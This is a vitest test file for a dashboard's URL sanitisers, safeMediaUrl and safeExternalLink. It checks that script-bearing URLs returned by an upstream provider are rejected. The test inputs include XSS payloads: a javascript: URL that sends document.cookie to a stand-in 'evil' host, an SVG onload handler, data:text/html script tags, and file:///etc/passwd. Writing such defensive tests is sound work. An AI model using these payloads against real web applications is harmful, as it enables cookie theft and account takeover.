// A provider response is untrusted input: an OpenAI-compatible node pointed at
// a hostile endpoint can return a URL with a script scheme. Such a value in an
// <a href> or <img src> executes in the dashboard's own origin, which is the
// same origin that holds the session cookie and the stored API keys.
import { describe, it, expect } from "vitest";
import { safeMediaUrl, safeExternalLink } from "../../src/shared/utils/safeUrl.js";

describe("safe media URLs", () => {
  it("allows ordinary http(s) image URLs", () => {
    expect(safeMediaUrl("https://cdn.example.com/a.png")).toBe("https://cdn.example.com/a.png");
    expect(safeMediaUrl("http://127.0.0.1:20128/a.png")).toBe("http://127.0.0.1:20128/a.png");
  });

  it("rejects a javascript: URL", () => {
    expect(safeMediaUrl("javascript:fetch('//evil/'+document.cookie)")).toBe("");
    expect(safeMediaUrl("JavaScript:alert(1)")).toBe("");
  });

  it("rejects other script-bearing schemes", () => {
    expect(safeMediaUrl("vbscript:msgbox(1)")).toBe("");
    expect(safeMediaUrl("file:///etc/passwd")).toBe("");
  });

  it("allows inline raster images but not inline SVG or HTML", () => {
    expect(safeMediaUrl("data:image/png;base64,iVBORw0KGgo=")).toBe("data:image/png;base64,iVBORw0KGgo=");
    expect(safeMediaUrl("data:image/svg+xml,<svg onload=alert(1)>")).toBe("");
    expect(safeMediaUrl("data:text/html,<script>alert(1)</script>")).toBe("");
  });

  it("rejects an empty or malformed URL", () => {
    expect(safeMediaUrl("")).toBe("");
    expect(safeMediaUrl("not a url")).toBe("");
    expect(safeMediaUrl(undefined)).toBe("");
  });
});

describe("safe external links", () => {
  it("allows http and https", () => {
    expect(safeExternalLink("https://github.com/kevinjoy89/Orlaya/releases")).toBe(
      "https://github.com/kevinjoy89/Orlaya/releases"
    );
    expect(safeExternalLink("http://example.com/x")).toBe("http://example.com/x");
  });

  it("rejects a javascript: URL from an upstream feed", () => {
    expect(safeExternalLink("javascript:alert(document.cookie)")).toBe("");
  });

  it("rejects data: and other schemes", () => {
    expect(safeExternalLink("data:text/html,<script>alert(1)</script>")).toBe("");
    expect(safeExternalLink("file:///etc/passwd")).toBe("");
  });
});
